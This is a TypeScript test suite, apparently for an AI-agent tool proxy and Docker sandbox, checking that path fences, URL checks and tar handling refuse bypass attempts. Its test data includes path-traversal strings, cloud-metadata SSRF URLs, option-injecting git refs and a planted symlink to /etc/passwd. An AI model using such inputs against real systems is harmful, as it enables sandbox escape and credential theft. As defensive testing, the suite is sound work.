import { approvalProof } from "@ll/durable-kernel";
import { constants as bufferConstants } from "node:buffer";
import { execFileSync } from "node:child_process";
import { chmodSync, mkdirSync, mkdtempSync, readdirSync, readFileSync, rmSync, symlinkSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { afterEach, describe, expect, it } from "vitest";
import { ToolError } from "../src/vault.js";
import {
  assertInferenceOnlyUrl,
  assertOwnedPaths,
  assertSafeBranchName,
  assertZeroSecretSandboxEnv,
  createDockerSandboxDriver,
  createFileFinanceLedger,
  createFixtureGiteeAdapter,
  createLiveDingTalkSender,
  createLiveGiteeAdapter,
  createProxyApp,
  defaultExec,
  deriveGiteeGitUrl,
  forceRemove,
  gitRemoteAuthEnv,
  normalizeTarModes,
  ProxyDb,
  redactSecrets,
  resolveProxyEnv,
  sandboxContainerId,
  SandboxRunner,
  Vault,
  type ExecFn,
  type SandboxBlueprintInput,
  type SandboxDriverResult,
  type SandboxRunInput,
} from "../src/index.js";

const SECRET = "appr-secret";
const dirs: string[] = [];
const tmp = (p: string) => {
  const d = mkdtempSync(join(tmpdir(), p));
  dirs.push(d);
  return d;
};
afterEach(() => {
  while (dirs.length) forceRemove(dirs.pop()!); // fake containers may hold 0500 directories
});

describe("owned_paths fence: spelling and location bypasses (B1)", () => {
  it.each([
    ["./docs/invariants.json", ["**"]],
    ["docs//invariants.json", ["docs/**"]],
    ["docs/./invariants.json", ["docs/**"]],
    [".git/hooks/pre-commit", ["**"]],
    [".git/config", ["**"]],
    ["sub/.git/config", ["**"]],
    ["apps/foo/Dockerfile", ["apps/**"]],
    ["apps/foo/Dockerfile.prod", ["apps/**"]],
    ["deploy/.env", ["deploy/**"]],
    ["deploy/.env.production", ["deploy/**"]],
    ["deploy/docker-compose.override.yml", ["deploy/**"]],
    [".GITHUB/workflows/ci.yml", ["**"]],
    ["src\\..\\docs\\invariants.json", ["**"]],
    ["src/a.ts\0", ["**"]],
    ["C:/x/a.ts", ["**"]],
  ])("%j with owned %j -> 403", (file, owned) => {
    expect(() => assertOwnedPaths([file], owned)).toThrow(expect.objectContaining({ code: "OWNED_PATHS_VIOLATION", status: 403 }));
  });

  it("still allows ordinary owned files", () => {
    expect(() => assertOwnedPaths(["src/orders/service.ts", "src/.envelope.ts"], ["src/**"])).not.toThrow();
  });
});

describe("inference-only LLM URL (M1)", () => {
  it.each([
    "http://llm:3425/%6dcp/github/v1",
    "http://llm:3425/v1/..%2finternal",
    "http://gateway:4000/v1",
    "http://proxy-tech:4101/v1",
    "http://llm:3425/api/approvals/v1",
    "http://llm:3425/v1/_world",
    "http://llm:3425/",
    "http://llm:3425/v1?x=/internal",
    "http://gateway.:4000/v1",
    "http://proxy-tech.ll-agent_tech:4101/v1",
    "http://169.254.169.254/v1",
    "http://[::ffff:169.254.169.254]/v1",
    "http://[::ffff:0:0]/v1",
  ])("%s is refused", (u) => {
    expect(() => assertInferenceOnlyUrl(u)).toThrow(expect.objectContaining({ code: "UNSAFE_LLM_PROXY_URL" }));
  });
  it("accepts a /v1 base and enforces an optional host allowlist", () => {
    expect(assertInferenceOnlyUrl("http://llm-gw:3425/v1/")).toBe("http://llm-gw:3425/v1");
    expect(() => assertInferenceOnlyUrl("http://other:3425/v1", ["llm-gw:3425"])).toThrow(/allowlist/);
    expect(() => assertInferenceOnlyUrl("http://127.0.0.1:4000/v1", ["llm-gw:3425"])).toThrow(/allowlist/);
    expect(assertInferenceOnlyUrl("http://LLM-GW.:3425/v1", ["llm-gw:3425"])).toBe("http://llm-gw:3425/v1");
  });
});

const ok = (over: Partial<SandboxDriverResult> = {}): SandboxDriverResult => ({
  containerId: "x",
  candidateSha: "sha-1",
  changedFiles: ["src/a.ts"],
  diffSummary: "1 file",
  checksSummary: "ok",
  rounds: 1,
  ...over,
});
const input: SandboxBlueprintInput = { taskId: "sre-1", idemKey: "sre-1:sb", taskPrompt: "fix", ownedPaths: ["src/**"] };

describe("sandbox_jobs through the real runBlueprint path (B2, M7)", () => {
  it("persists the container id before launch, and a restarted proxy re-attaches instead of launching again", async () => {
    const db = new ProxyDb(":memory:");
    const runIds: string[] = [];
    // process 1 launches and "crashes" (the run never settles)
    const p1 = new SandboxRunner({ db, driver: { run: (i) => (runIds.push(i.containerId), new Promise(() => {})) } });
    void p1.runBlueprint(input);
    await Promise.resolve();
    const row = db.getSandboxJob(input.idemKey);
    expect(row).toMatchObject({ status: "RUNNING", container_id: sandboxContainerId(input.idemKey), launch_count: 1 });

    // process 2: same DB, fresh runner
    const reattached: string[] = [];
    const p2 = new SandboxRunner({
      db,
      driver: {
        run: async () => {
          throw new Error("must not launch a second container");
        },
        reattach: async (id) => (reattached.push(id), ok({ containerId: id })),
      },
    });
    const r = await p2.runBlueprint(input);
    expect(reattached).toEqual([runIds[0]]);
    expect(r).toMatchObject({ reattached: true, launchCount: 1, candidateSha: "sha-1" });
    expect(db.getSandboxJob(input.idemKey).status).toBe("DONE");
  });

  it("relaunches only when the crashed container is gone, and counts it", async () => {
    const db = new ProxyDb(":memory:");
    db.insertSandboxJob({ idemKey: input.idemKey, taskId: "sre-1", containerId: "ll-sb-gone", startedAt: 1 });
    let runs = 0;
    const r = await new SandboxRunner({ db, driver: { run: async (i) => (runs++, ok({ containerId: i.containerId })), reattach: async () => null } }).runBlueprint(input);
    expect(runs).toBe(1);
    expect(r).toMatchObject({ reattached: false, launchCount: 2, containerId: "ll-sb-gone" });
  });

  it("re-attached results go through the same fuse and fence", async () => {
    const db = new ProxyDb(":memory:");
    db.insertSandboxJob({ idemKey: input.idemKey, taskId: "sre-1", containerId: "c", startedAt: 1 });
    const runner = new SandboxRunner({ db, driver: { run: async () => ok(), reattach: async () => ok({ changedFiles: [".github/workflows/x.yml"] }) } });
    await expect(runner.runBlueprint(input)).rejects.toMatchObject({ code: "OWNED_PATHS_VIOLATION" });
    expect(db.getSandboxJob(input.idemKey).status).toBe("FAILED");
  });

  it("a tripped fuse keeps its diagnostics and a retry replays the failure without a new container", async () => {
    const db = new ProxyDb(":memory:");
    let runs = 0;
    const runner = new SandboxRunner({ db, driver: { run: async () => (runs++, ok({ rounds: 3, checksSummary: "tsc failed x3" })) } });
    await expect(runner.runBlueprint(input)).rejects.toMatchObject({ code: "CHECK_FUSE_TRIPPED", status: 429 });
    const row = db.getSandboxJob(input.idemKey);
    expect(row.status).toBe("FAILED");
    expect(JSON.parse(row.checks_json)).toEqual({ summary: "tsc failed x3", rounds: 3 });
    expect(JSON.parse(row.changed_files)).toEqual(["src/a.ts"]);
    await expect(runner.runBlueprint(input)).rejects.toMatchObject({ code: "CHECK_FUSE_TRIPPED", status: 429 });
    expect(runs).toBe(1);
  });

  it("the proxy hands a concurrent call with the same key to the runner instead of 409 IN_FLIGHT", async () => {
    const db = new ProxyDb(":memory:");
    let release!: () => void;
    let runs = 0;
    const sandbox = new SandboxRunner({ db, driver: { run: (i) => (runs++, new Promise((r) => (release = () => r(ok({ containerId: i.containerId }))))) } });
    const app = createProxyApp({ domain: "tech", db, approvalSecret: SECRET, callers: { tok: { name: "host-tech" } }, sandbox });
    const call = () =>
      app.request("/v1/tools/sandbox_run_blueprint", {
        method: "POST",
        headers: { "content-type": "application/json", authorization: "Bearer tok", "x-task-id": "sre-1", "idempotency-key": "sre-1:sb" },
        body: JSON.stringify({ args: { task_prompt: "fix", owned_paths: ["src/**"] } }),
      });
    const a = call();
    await new Promise((r) => setTimeout(r, 10));
    const b = call();
    await new Promise((r) => setTimeout(r, 10));
    release();
    const [ra, rb] = await Promise.all([a, b]);
    expect([ra.status, rb.status]).toEqual([200, 200]);
    expect(runs).toBe(1);
  });
});

// ------------------------------------------------------------------ docker driver with real git

function gitRepo(): string {
  const repo = tmp("sb-repo-");
  const g = (...a: string[]) => execFileSync("git", ["-C", repo, ...a], { stdio: "pipe" });
  g("init", "-q", "-b", "main");
  mkdirSync(join(repo, "src"));
  mkdirSync(join(repo, "docs"));
  writeFileSync(join(repo, "src/a.ts"), "export const a = 1;\n");
  writeFileSync(join(repo, "docs/invariants.json"), "{}\n");
  g("add", "-A");
  g("-c", "user.name=t", "-c", "user.email=t@t", "commit", "-qm", "init");
  return repo;
}

/**
 * Real git and a real tar; `docker` is emulated: each container is a directory whose /workspace receives the
 * streamed archive (`cp -a -`), `start` runs `act` against it like the sandbox image would, `cp` copies it out.
 */
function fakeDocker(act: (workspace: string) => void, report: unknown = { checksSummary: "typecheck ✔", rounds: 1, changedFiles: ["src/a.ts"] }, tarFormat?: string) {
  const calls: string[][] = [];
  const root = tmp("fake-docker-");
  const containers = new Map<string, { dir: string; base: string; branch: string; state: string }>();
  const inputs: Buffer[] = [];
  const ok = (stdout = "") => ({ code: 0, stdout, stderr: "", raw: Buffer.from(stdout) });
  const exec: ExecFn = async (cmd, args, o) => {
    if (cmd !== "docker") return defaultExec(cmd, args, o);
    calls.push(args);
    const [sub] = args;
    if (sub === "ps") return ok([...containers].map(([name, c]) => `${name} ${c.state}`).join("\n"));
    if (sub === "create") {
      const name = args[args.indexOf("--name") + 1]!;
      const base = args.find((a) => a.startsWith("ll.base="))!.slice("ll.base=".length);
      const branch = args.find((a) => a.startsWith("ll.branch="))?.slice("ll.branch=".length) ?? "";
      const dir = join(root, name);
      mkdirSync(join(dir, "workspace"), { recursive: true });
      containers.set(name, { dir, base, branch, state: "created" });
      return ok(`${name}\n`);
    }
    const name = (sub === "cp" ? (args[1] === "-a" ? args[3]! : args[1]!) : args[args.length - 1]!).split(":")[0]!;
    const c = containers.get(name);
    if (sub === "rm") return (containers.delete(name), ok());
    if (!c) return { code: 1, stdout: "", stderr: "No such container", raw: Buffer.alloc(0) };
    if (sub === "cp" && args[1] === "-a") {
      inputs.push(Buffer.from(o!.input!));
      execFileSync("tar", ["-x", "-C", join(c.dir, "workspace")], { input: o!.input });
      return ok();
    }
    if (sub === "cp" && args[2] === "-") {
      const raw = execFileSync("tar", [...(tarFormat ? [`--format=${tarFormat}`] : []), "-c", "-f", "-", "-C", join(c.dir, "workspace"), "."], { maxBuffer: 64 * 1024 * 1024 });
      return { code: 0, stdout: "", stderr: "", raw };
    }
    if (sub === "cp") throw new Error(`unexpected docker cp ${args.join(" ")}`);
    if (sub === "start") {
      act(join(c.dir, "workspace"));
      c.state = "exited";
      return ok();
    }
    // Mirrors `docker inspect -f '{{index .Config.Labels "ll.base"}} {{index .Config.Labels "ll.branch"}}'` (empty label -> "").
    if (sub === "inspect") return ok(args[2]!.includes("ll.base") ? `${c.base} ${c.branch}\n` : `${c.state}\n`);
    if (sub === "wait") return ok("0\n");
    if (sub === "logs") return ok(`building...\n${typeof report === "string" ? report : JSON.stringify(report)}\n`);
    return ok();
  };
  return { exec, calls, containers, inputs };
}

describe("docker sandbox driver: host-side isolation (B1, R2-B1)", () => {
  const run = (repo: string, exec: ExecFn, over: Partial<typeof input> = {}) =>
    new SandboxRunner({
      db: new ProxyDb(":memory:"),
      log: () => {},
      driver: createDockerSandboxDriver({ image: "sb:1", repoRoot: repo, scratchDir: tmp("sb-scratch-"), exec }),
    }).runBlueprint({ ...input, ...over });

  it("streams the base commit into the container, derives changes with git, commits them, never touches the checkout", async () => {
    const repo = gitRepo();
    const { exec, calls, containers } = fakeDocker((ws) => writeFileSync(join(ws, "src/a.ts"), "export const a = 2;\n"));
    const r = await run(repo, exec);
    const createArgs = calls.find((c) => c[0] === "create")!;
    expect(createArgs).toEqual(expect.arrayContaining(["--memory", "--pids-limit", "--user", "--cap-drop=ALL", "--read-only"]));
    expect(createArgs.join(" ")).not.toContain(repo);
    expect(createArgs).not.toContain("-v");
    expect(r.changedFiles).toEqual(["src/a.ts"]);
    expect(execFileSync("git", ["-C", repo, "show", `${r.candidateSha}:src/a.ts`], { encoding: "utf8" })).toBe("export const a = 2;\n");
    expect(execFileSync("git", ["-C", repo, "rev-parse", `refs/ll-sandbox/${r.containerId}`], { encoding: "utf8" }).trim()).toBe(r.candidateSha);
    expect(readFileSync(join(repo, "src/a.ts"), "utf8")).toBe("export const a = 1;\n");
    expect(execFileSync("git", ["-C", repo, "status", "--porcelain"], { encoding: "utf8" })).toBe("");
    expect(containers.size).toBe(0); // removed after DONE was persisted
  });

  it.skipIf(process.platform === "win32").each(["pax", "gnu"])("%s archives preserve tracked long/Chinese relative symlinks but reject new symlinks (R5-M2)", async (format) => {
    const repo = gitRepo();
    const longTarget = `../docs/${"long-".repeat(24)}file.txt`;
    const chineseTarget = "../docs/参考资料.txt";
    symlinkSync(longTarget, join(repo, "src/long-link"));
    symlinkSync(chineseTarget, join(repo, "src/中文链接"));
    execFileSync("git", ["-C", repo, "add", "-A"]);
    execFileSync("git", ["-C", repo, "-c", "commit.gpgsign=false", "-c", "user.name=t", "-c", "user.email=t@t", "commit", "-qm", "tracked symlinks"]);
    const unchanged = fakeDocker((ws) => writeFileSync(join(ws, "src/a.ts"), "normal change\n"), undefined, format);
    const result = await run(repo, unchanged.exec);
    expect(result.changedFiles).toEqual(["src/a.ts"]);
    expect(execFileSync("git", ["-C", repo, "show", `${result.candidateSha}:src/long-link`], { encoding: "utf8" })).toBe(longTarget);
    expect(execFileSync("git", ["-C", repo, "show", `${result.candidateSha}:src/中文链接`], { encoding: "utf8" })).toBe(chineseTarget);
    const added = fakeDocker((ws) => symlinkSync(longTarget, join(ws, "src/new-link")), undefined, format);
    await expect(run(repo, added.exec)).rejects.toMatchObject({ code: "OWNED_PATHS_VIOLATION", status: 403 });
  });

  it("archive files are owned by the sandbox user, not root", async () => {
    const repo = gitRepo();
    const { exec, inputs } = fakeDocker((ws) => writeFileSync(join(ws, "src/a.ts"), "y\n"));
    await run(repo, exec);
    const tar = inputs[0]!;
    const owners = new Set<string>();
    for (let off = 0; off + 512 <= tar.length; ) {
      const h = tar.subarray(off, off + 512);
      if (h.every((b) => b === 0)) break;
      const field = (a: number, b: number) => h.subarray(a, b).toString("ascii").replace(/\0.*$/, "").trim();
      owners.add(`${parseInt(field(108, 116), 8)}:${parseInt(field(116, 124), 8)}`);
      off += 512 + Math.ceil(parseInt(field(124, 136) || "0", 8) / 512) * 512;
    }
    expect([...owners]).toEqual(["1000:1000"]);
  });

  it("ignores the container's self-reported changedFiles: a hidden protected edit is caught", async () => {
    const repo = gitRepo();
    const { exec, containers } = fakeDocker((ws) => {
      writeFileSync(join(ws, "src/a.ts"), "x\n");
      writeFileSync(join(ws, "docs/invariants.json"), '{"pwned":true}\n');
    });
    await expect(run(repo, exec)).rejects.toMatchObject({ code: "OWNED_PATHS_VIOLATION" });
    expect(readFileSync(join(repo, "docs/invariants.json"), "utf8")).toBe("{}\n");
    expect(containers.size).toBe(0);
    expect(execFileSync("git", ["-C", repo, "for-each-ref", "refs/ll-sandbox"], { encoding: "utf8" })).toBe("");
  });

  it.skipIf(process.platform === "win32")("refuses symlinks planted inside owned paths, and files named like pathspec magic are taken literally", async () => {
    const repo = gitRepo();
    const { exec } = fakeDocker((ws) => symlinkSync("/etc/passwd", join(ws, "src/link.ts")));
    await expect(run(repo, exec)).rejects.toMatchObject({ code: "OWNED_PATHS_VIOLATION", message: expect.stringMatching(/symlink/) });
    const { exec: exec2 } = fakeDocker((ws) => writeFileSync(join(ws, "src/:(top)x.ts"), "1\n"));
    expect((await run(gitRepo(), exec2)).changedFiles).toEqual(["src/:(top)x.ts"]);
  });

  it.each(["--lock", "--no-checkout", "-b", "HEAD:src", "a..b", "x y"])("refuses option-like or unsafe base_ref %j before running git", async (ref) => {
    const repo = gitRepo();
    const { exec, calls } = fakeDocker(() => {});
    await expect(run(repo, exec, { baseRef: ref })).rejects.toMatchObject({ code: "BAD_ARGS", status: 400 });
    expect(calls).toHaveLength(0);
  });

  it("an unknown base_ref is a clean error; a real one is resolved to its commit", async () => {
    const repo = gitRepo();
    await expect(run(repo, fakeDocker(() => {}).exec, { baseRef: "no-such-branch" })).rejects.toMatchObject({ code: "SANDBOX_HOST_ERROR" });
    const r = await run(repo, fakeDocker((ws) => writeFileSync(join(ws, "src/a.ts"), "z\n")).exec, { baseRef: "main" });
    expect(r.baseSha).toBe(execFileSync("git", ["-C", repo, "rev-parse", "main"], { encoding: "utf8" }).trim());
  });

  it.each([
    ["not json", "SANDBOX_BAD_OUTPUT", 502],
    [{ rounds: 0 }, "SANDBOX_BAD_OUTPUT", 502],
    [{ rounds: -1 }, "SANDBOX_BAD_OUTPUT", 502],
    [{ rounds: 3 }, "CHECK_FUSE_TRIPPED", 429],
  ])("container report %j -> %s", async (report, code, status) => {
    const repo = gitRepo();
    const { exec } = fakeDocker((ws) => writeFileSync(join(ws, "src/a.ts"), "q\n"), report);
    await expect(run(repo, exec)).rejects.toMatchObject({ code, status });
    expect(execFileSync("git", ["-C", repo, "for-each-ref", "refs/ll-sandbox"], { encoding: "utf8" })).toBe("");
  });

  it("re-attaches to a container a crashed proxy left behind", async () => {
    const repo = gitRepo();
    const scratch = tmp("sb-scratch-");
    const { exec, calls, containers } = fakeDocker((ws) => writeFileSync(join(ws, "src/a.ts"), "export const a = 3;\n"));
    const db = new ProxyDb(":memory:");
    // process 1: the container is started, then the proxy dies before `docker wait` returns
    const hanging: ExecFn = (cmd, args, o) => (cmd === "docker" && args[0] === "wait" ? new Promise(() => {}) : exec(cmd, args, o));
    const driver1 = createDockerSandboxDriver({ image: "sb:1", repoRoot: repo, scratchDir: scratch, exec: hanging });
    void new SandboxRunner({ db, driver: driver1 }).runBlueprint(input);
    for (let i = 0; i < 100 && !calls.some((c) => c[0] === "start"); i++) await new Promise((r) => setTimeout(r, 20));
    // process 2
    const driver2 = createDockerSandboxDriver({ image: "sb:1", repoRoot: repo, scratchDir: scratch, exec });
    const r = await new SandboxRunner({ db, driver: driver2 }).runBlueprint(input);
    expect(r).toMatchObject({ reattached: true, launchCount: 1, changedFiles: ["src/a.ts"] });
    expect(calls.filter((c) => c[0] === "create")).toHaveLength(1);
    expect(containers.size).toBe(0);
  });

  it.skipIf(process.platform === "win32")("a sandbox that chmods its files 0500/0400 can neither break the copy-out nor leave undeletable scratch (R3-B3)", async () => {
    const repo = gitRepo();
    const scratch = tmp("sb-scratch-");
    const { exec } = fakeDocker((ws) => {
      mkdirSync(join(ws, "src/ro"));
      writeFileSync(join(ws, "src/ro/f.ts"), "export const f = 1;\n");
      chmodSync(join(ws, "src/ro/f.ts"), 0o400);
      chmodSync(join(ws, "src/ro"), 0o500);
    });
    const db = new ProxyDb(":memory:");
    const r = await new SandboxRunner({ db, log: () => {}, driver: createDockerSandboxDriver({ image: "sb:1", repoRoot: repo, scratchDir: scratch, exec }) }).runBlueprint(input);
    expect(r.changedFiles).toEqual(["src/ro/f.ts"]);
    expect(execFileSync("git", ["-C", repo, "show", `${r.candidateSha}:src/ro/f.ts`], { encoding: "utf8" })).toBe("export const f = 1;\n");
    expect(readdirSync(scratch)).toEqual([]);
  });

  it.skipIf(process.platform === "win32")("a FIFO from the sandbox is refused before anything is extracted on the host (R4-M3)", async () => {
    const repo = gitRepo();
    const scratch = tmp("sb-scratch-");
    const { exec, calls } = fakeDocker((ws) => execFileSync("mkfifo", [join(ws, "src/a.ts.pipe")]));
    const extracted: string[][] = [];
    const spy: ExecFn = (cmd, args, o) => (cmd === "tar" && extracted.push(args), exec(cmd, args, o));
    const p = new SandboxRunner({ db: new ProxyDb(":memory:"), log: () => {}, driver: createDockerSandboxDriver({ image: "sb:1", repoRoot: repo, scratchDir: scratch, exec: spy }) }).runBlueprint(input);
    await expect(p).rejects.toMatchObject({ code: "OWNED_PATHS_VIOLATION", status: 403, message: expect.stringMatching(/special file/) });
    expect(extracted).toEqual([]);
    expect(calls.some((c) => c[0] === "cp" && c[2] === "-")).toBe(true);
    expect(readdirSync(scratch)).toEqual([]);
  });

  it("tar headers with a bad size or an escaping name are refused (R4-M3)", () => {
    const header = (name: string, size: string, type = "0") => {
      const h = Buffer.alloc(512);
      h.write(name, 0, "utf8");
      h.write("0000644\0", 100, "ascii");
      h.write(size, 124, "ascii");
      h.write(type, 156, "ascii");
      h.write("ustar\0" + "00", 257, "ascii");
      return h;
    };
    const end = Buffer.alloc(1024);
    expect(() => normalizeTarModes(Buffer.concat([header("a", "zz\0"), end]))).toThrow(expect.objectContaining({ code: "SANDBOX_BAD_OUTPUT" }));
    expect(() => normalizeTarModes(Buffer.concat([header("a", "00000077777\0"), end]))).toThrow(expect.objectContaining({ code: "SANDBOX_BAD_OUTPUT" }));
    expect(() => normalizeTarModes(Buffer.concat([header("../x", "00000000000\0"), end]))).toThrow(expect.objectContaining({ code: "OWNED_PATHS_VIOLATION" }));
    expect(() => normalizeTarModes(Buffer.concat([header("dev", "00000000000\0", "3"), end]))).toThrow(expect.objectContaining({ code: "OWNED_PATHS_VIOLATION" }));
    const ok = normalizeTarModes(Buffer.concat([header("src/a.ts", "00000000000\0"), end]));
    expect(ok.subarray(100, 107).toString()).toBe("0000644");
  });

  it("a container left in 'created' by a crash mid-copy is discarded and relaunched, never started (R3-B3)", async () => {
    const repo = gitRepo();
    const scratch = tmp("sb-scratch-");
    const { exec, calls, containers } = fakeDocker((ws) => writeFileSync(join(ws, "src/a.ts"), "export const a = 4;\n"));
    const db = new ProxyDb(":memory:");
    // process 1 dies while streaming the base commit in: the container exists but is empty and never ran
    let copying = false;
    const dies: ExecFn = (cmd, args, o) => (cmd === "docker" && args[0] === "cp" && args[1] === "-a" ? ((copying = true), new Promise(() => {})) : exec(cmd, args, o));
    void new SandboxRunner({ db, driver: createDockerSandboxDriver({ image: "sb:1", repoRoot: repo, scratchDir: scratch, exec: dies }) }).runBlueprint(input);
    for (let i = 0; i < 100 && !copying; i++) await new Promise((r) => setTimeout(r, 20));
    expect([...containers.values()][0]!.state).toBe("created");
    const r = await new SandboxRunner({ db, log: () => {}, driver: createDockerSandboxDriver({ image: "sb:1", repoRoot: repo, scratchDir: scratch, exec }) }).runBlueprint(input);
    expect(r).toMatchObject({ reattached: false, launchCount: 2, changedFiles: ["src/a.ts"] });
    const reattach = calls.findIndex((c) => c[0] === "inspect");
    expect(calls[reattach + 1]![0]).toBe("rm"); // the half-filled container is removed, not started
    expect(calls.filter((c) => c[0] === "create")).toHaveLength(2);
    expect(calls.filter((c) => c[0] === "start")).toHaveLength(1);
  });

  it("a git index.lock left by a crash does not wedge the re-attach (R3-B3)", async () => {
    const repo = gitRepo();
    const scratch = tmp("sb-scratch-");
    const { exec, calls } = fakeDocker((ws) => writeFileSync(join(ws, "src/a.ts"), "export const a = 5;\n"));
    const db = new ProxyDb(":memory:");
    const hanging: ExecFn = (cmd, args, o) => (cmd === "docker" && args[0] === "wait" ? new Promise(() => {}) : exec(cmd, args, o));
    void new SandboxRunner({ db, driver: createDockerSandboxDriver({ image: "sb:1", repoRoot: repo, scratchDir: scratch, exec: hanging }) }).runBlueprint(input);
    for (let i = 0; i < 100 && !calls.some((c) => c[0] === "start"); i++) await new Promise((r) => setTimeout(r, 20));
    writeFileSync(join(scratch, `${sandboxContainerId(input.idemKey)}.index.lock`), "");
    const r = await new SandboxRunner({ db, log: () => {}, driver: createDockerSandboxDriver({ image: "sb:1", repoRoot: repo, scratchDir: scratch, exec }) }).runBlueprint(input);
    expect(r).toMatchObject({ reattached: true, changedFiles: ["src/a.ts"] });
    expect(readdirSync(scratch)).toEqual([]);
  });

  it("a tripped check fuse keeps the reported checks on the job and writes no ref (R3-M5)", async () => {
    const repo = gitRepo();
    const { exec } = fakeDocker((ws) => writeFileSync(join(ws, "src/a.ts"), "x\n"), { checksSummary: "test ✘ (3 rounds)", rounds: 3 });
    const db = new ProxyDb(":memory:");
    const p = new SandboxRunner({ db, log: () => {}, driver: createDockerSandboxDriver({ image: "sb:1", repoRoot: repo, scratchDir: tmp("s-"), exec }) }).runBlueprint(input);
    await expect(p).rejects.toMatchObject({ code: "CHECK_FUSE_TRIPPED", status: 429 });
    const job = db.getSandboxJob(input.idemKey)!;
    expect(job.status).toBe("FAILED");
    expect(JSON.parse(job.checks_json!)).toEqual({ summary: "test ✘ (3 rounds)", rounds: 3 });
    expect(execFileSync("git", ["-C", repo, "for-each-ref", "refs/ll-sandbox"], { encoding: "utf8" })).toBe("");
  });

  it("docker wait failing for a reason other than the deadline is a 502 host error, not a timeout (R3-M5)", async () => {
    const repo = gitRepo();
    const { exec } = fakeDocker(() => {});
    const broken: ExecFn = (cmd, args, o) =>
      cmd === "docker" && args[0] === "wait" ? Promise.resolve({ code: 1, stdout: "", stderr: "Error response from daemon: No such container", raw: Buffer.alloc(0) }) : exec(cmd, args, o);
    const p = new SandboxRunner({ db: new ProxyDb(":memory:"), log: () => {}, driver: createDockerSandboxDriver({ image: "sb:1", repoRoot: repo, scratchDir: tmp("s-"), exec: broken }) }).runBlueprint(input);
    await expect(p).rejects.toMatchObject({ code: "SANDBOX_HOST_ERROR", status: 502 });
  });

  it("sandboxes run one at a time by default (ICC stays on, so a slot is the isolation) (R4)", async () => {
    let live = 0;
    let peak = 0;
    const driver = {
      run: async (i: SandboxRunInput) => {
        peak = Math.max(peak, ++live);
        await new Promise((r) => setTimeout(r, 20));
        live--;
        return ok({ containerId: i.containerId });
      },
    };
    const r = new SandboxRunner({ db: new ProxyDb(":memory:"), driver });
    await Promise.all([1, 2, 3].map((n) => r.runBlueprint({ ...input, idemKey: `k${n}` })));
    expect(peak).toBe(1);
    const r2 = new SandboxRunner({ db: new ProxyDb(":memory:"), driver, maxConcurrent: 3 });
    peak = 0;
    await Promise.all([1, 2, 3].map((n) => r2.runBlueprint({ ...input, idemKey: `k${n}` })));
    expect(peak).toBe(3);
  });

  it.each([NaN, Infinity, 0, -1, 1.5])("invalid concurrency %s fails closed", (maxConcurrent) => {
    expect(() => new SandboxRunner({ db: new ProxyDb(":memory:"), maxConcurrent })).toThrow(/positive integer/);
  });

  it.each(["inspect", "wait"])("a daemon outage at %s keeps the job/container and permits an HTTP retry with the same key (R5-M3)", async (failedCommand) => {
    const db = new ProxyDb(":memory:");
    const repo = gitRepo();
    const { exec, calls, containers } = fakeDocker((ws) => writeFileSync(join(ws, "src/a.ts"), "recovered\n"));
    const opts = { image: "sb:1", repoRoot: repo, scratchDir: tmp("s-") };
    let waiting = false;
    const crash: ExecFn = (cmd, args, o) => cmd === "docker" && args[0] === "wait" ? (waiting = true, new Promise(() => {})) : exec(cmd, args, o);
    void new SandboxRunner({ db, driver: createDockerSandboxDriver({ ...opts, exec: crash }) }).runBlueprint(input);
    for (let n = 0; n < 100 && !waiting; n++) await new Promise((r) => setTimeout(r, 20));
    expect(waiting).toBe(true);
    calls.length = 0;
    let down = true;
    const flaky: ExecFn = (cmd, args, o) => cmd === "docker" && args[0] === failedCommand && down
      ? Promise.resolve({ code: 1, stdout: "", stderr: "Cannot connect to the Docker daemon", raw: Buffer.alloc(0) }) : exec(cmd, args, o);
    const sandbox = new SandboxRunner({ db, driver: createDockerSandboxDriver({ ...opts, exec: flaky }) });
    const app = createProxyApp({ domain: "tech", db, approvalSecret: SECRET, callers: { tok: { name: "h" } }, sandbox });
    const call = () => app.request("/v1/tools/sandbox_run_blueprint", {
      method: "POST", headers: { "content-type": "application/json", authorization: "Bearer tok", "x-task-id": input.taskId, "idempotency-key": input.idemKey },
      body: JSON.stringify({ args: { task_prompt: input.taskPrompt, owned_paths: input.ownedPaths } }),
    });
    const first = await call();
    expect(first.status).toBe(502);
    expect(db.getSandboxJob(input.idemKey)).toMatchObject({ status: "RUNNING", launch_count: 1 });
    expect(db.db.prepare("SELECT status, response FROM idem WHERE key=?").get(input.idemKey)).toEqual({ status: "IN_FLIGHT", response: null });
    expect(calls.some((c) => c[0] === "rm")).toBe(false);
    expect(containers.size).toBe(1);
    down = false;
    const retry = await call();
    expect(retry.status).toBe(200);
    expect(await retry.json()).toMatchObject({ ok: true, result: { reattached: true, launchCount: 1 } });
    expect(db.getSandboxJob(input.idemKey).status).toBe("DONE");
    expect(containers.size).toBe(0);
  });

  it("a restarted proxy counts an orphan even without a DB row, and only starts new work once it exits (R5-M3, R6-S1)", async () => {
    const db = new ProxyDb(":memory:");
    const { exec, calls, containers } = fakeDocker(() => {});
    containers.set("orphan", { dir: "unused", base: "unused", state: "running", branch: "" });
    const logs: string[] = [];
    const sandbox = new SandboxRunner({ db, log: (m) => logs.push(m), driver: createDockerSandboxDriver({ image: "sb:1", repoRoot: gitRepo(), scratchDir: tmp("s-"), exec }) });
    await sandbox.initialize();
    expect(logs.join("\n")).toContain("orphan");
    await expect(sandbox.runBlueprint(input)).rejects.toMatchObject({ code: "SANDBOX_BUSY", status: 429 });
    expect(calls.some((c) => c[0] === "create" || c[0] === "rm")).toBe(false);
    // 429 before admission must not leave an orphan RUNNING row or inflate launchCount on the real first run.
    expect(db.getSandboxJob(input.idemKey)).toBeUndefined();
    containers.get("orphan")!.state = "exited";
    await expect(sandbox.runBlueprint(input)).resolves.toMatchObject({ changedFiles: [], launchCount: 1 });
    expect(calls.filter((c) => c[0] === "create")).toHaveLength(1);
    expect(containers.has("orphan")).toBe(true);
  });

  it.each(["cp", "start"])("docker %s failure cleans up its 'created' container and never deadlocks subsequent jobs (R6-B1)", async (failedStep) => {
    const db = new ProxyDb(":memory:");
    const repo = gitRepo();
    const { exec, calls, containers } = fakeDocker((ws) => writeFileSync(join(ws, "src/a.ts"), "ok\n"));
    let failFirst = true;
    const flaky: ExecFn = (cmd, args, o) => {
      const hit = cmd === "docker" && failFirst && (failedStep === "cp" ? args[0] === "cp" && args[1] === "-a" : args[0] === "start");
      if (hit) {
        failFirst = false;
        return Promise.resolve({ code: 1, stdout: "", stderr: `docker ${failedStep} failed`, raw: Buffer.alloc(0) });
      }
      return exec(cmd, args, o);
    };
